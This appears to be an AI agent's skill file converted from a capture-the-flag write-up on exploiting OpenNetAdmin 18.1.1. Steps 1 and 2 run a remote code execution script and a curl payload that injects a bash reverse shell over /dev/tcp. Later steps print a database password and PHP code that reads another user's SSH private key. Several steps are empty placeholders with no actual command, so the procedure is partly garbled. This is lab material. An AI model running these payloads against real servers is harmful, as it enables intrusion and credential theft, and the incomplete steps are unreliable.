---
id: challenge-imported-html-def985
name: Imported HTML (f9512e)
description: Public ctf 11 write-up for Imported HTML.
category: misc
triggers: [imported html, encoding, ctf 11, imported, html]
tools: [curl, python, file, john, openssl, git]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-ctf11-f4dd237b5396
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Imported HTML

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-f4dd237b5396.json` (`TECH-26B5671A9969C64E`)
**Source validation:** `imported`

## When to use

- Imported HTML
- encoding
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```bash
python3 ona-rce.py check http://{target_ip}/ona/
[*] OpenNetAdmin 18.1.1 - Remote Code Execution
[+] Connecting !
[+] The remote host is vulnerable!

python3 ona-rce.py exploit http://{target_ip}/ona/
[*] OpenNetAdmin 18.1.1 - Remote Code Execution
[+] Connecting !
[+] Connected Successfully!
sh$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

Then we get the shell of www-data
```

### 2. Documented command 2

Run the documented command 2 and inspect its output.

```bash
curl -s -d "xajax=window_submit&xajaxr=1574117726710&xajaxargs[]=tooltips&xajaxargs[]=ip%3D%3E;bash -c 'bash -i >%26 /dev/tcp/{target_ip}/443 0>%261'&xajaxargs[]=ping" http
://{target_ip}/ona/

or

use the exploit-db script
shell.sh http://{target_ip}/ona
bash -c 'bash -i >%26 /dev/tcp/{target_ip}/443 0>%261'
```

### 3. Documented command 3

Run the documented command 3 and inspect its output. Documented artifact: /* Include Files: Functions */ "inc_functions" => "$include/functions_general.inc.php", "inc_functions_gui" => "$include/functions_gui.inc.php", "inc_functions_db" => "$include/functions_db.inc.php", "inc_functions_auth" => "$include/functions_auth.inc.php", "inc_db_sessions" => "$include/adodb_sessions.inc.php", "inc_adodb" => "$include/adodb/adodb.inc.php", "inc_adodb_xml" => "$include/adodb/adodb-xmlschema03.inc.php", "inc_xajax_stuff" => "$include/xajax_setup.inc.php", "inc_diff" => "$include/DifferenceEngine.php",

### 4. Documented command 4

Run the documented command 4 and inspect its output. Documented artifact: ona_contexts=array ( 'DEFAULT' => array ( 'databases' => array ( 0 => array ( 'db_type' => 'mysqli', 'db_host' => 'localhost', 'db_login' => 'ona_sys', 'db_passwd' => 'n1nj4W4rri0R!', 'db_database' => 'ona_default', 'db_debug' => false, ), ), 'description' => 'Default data context', 'context_color' => '#D3DBFF', ), );

### 5. Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** id uid=1000(jimmy) gid=1000(jimmy) groups=1000(jimmy),1002(internal)

### 6. Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** php session_start(); if (!isset ($_SESSION['username'])) { header("Location: /index.php"); }; # Open Admin Trusted # OpenAdmin $output = shell_exec('cat /home/joanna/.ssh/id_rsa'); echo " ### Don't forget your "ninja" password Click here to logout [Session](logout.php)

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
